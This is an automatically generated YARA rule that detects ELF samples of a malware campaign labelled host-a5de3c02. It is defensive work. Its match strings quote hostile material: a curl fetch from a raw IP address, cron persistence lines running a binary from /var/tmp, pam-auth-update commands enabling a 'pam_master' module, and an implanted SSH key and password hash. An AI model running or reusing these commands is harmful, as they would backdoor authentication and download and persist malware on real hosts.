rule Sightlines_host_a5de3c02_unknown
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign host-a5de3c02"
        date = "2026-12-09"
        campaign = "host-a5de3c02"
        family = ""
        hash = "44924ba93dfbf85c068d15fff7c757590fb89486acdc80bd74293d82664413d1"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/host-a5de3c02.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "$6$cONA0kbmpUGiT1Vt$j7LdoaXFCMA5lr32B/LMOnvY3z7id6CUEfSl9hIl9lH0kSYNIq.NLLLnGJ7lPCuqnQqHwDnzWO19SNzw" ascii
        $s1 = "BXkMvZ6mX7LzCUM2PVHnVfVeCLdwiOINikzW9qzlr8WoHw4qEGJLuQBWXjJu+m2+FdaOD6PL53nY3w== ElPatrono1337" ascii
        $s2 = "kw6IwmhTZ+AcD3eDpgsTloqmVgcXDUmvjWR/fNiImmgU9wlw/lalf/WrIuCDp0PArQtjNg/vo7HUGq9SrEIE2jvyVW59mvoYOwfn" ascii
        $s3 = "DLUiguKZirZgpjZF2DDKK6WpZVTVpKcH+HEFdmFAqJInem/CRUE0bqjMr88bUyDjVw9FtJ5EmQenctjrFVaB7hswOaJBmFQmn9G/" ascii
        $s4 = "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEAoBjnno5GBoIuIYIhrJsQxF6OPHtAbOUIEFB+gdfb1tUTjs+f9zCMGkmNmH45fYVu" ascii
        $s5 = "DEBIAN_FRONTEND=noninteractive timeout 15 pam-auth-update --force </dev/null >/dev/null 2>&1" ascii
        $s6 = "DEBIAN_FRONTEND=noninteractive timeout 15 pam-auth-update --enable pam_master --force </dev/null >/d" ascii
        $s7 = "$Id: UPX 4.24 Copyright (C) 1996-2024 the UPX Team. All Rights Reserved. $" ascii
        $s8 = "@monthly /var/tmp/876c7af6/./01b51ec6 > /dev/null 2>&1 & disown" ascii
        $s9 = "@daily /var/tmp/876c7af6/./01b51ec6 > /dev/null 2>&1 & disown" ascii
        $s10 = "@reboot /var/tmp/876c7af6/./01b51ec6 > /dev/null 2>&1 & disown" ascii
        $s11 = "if curl -s --connect-timeout 15 195.24.237.240/.x/black3; then" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 40449800 and 12 of them
}
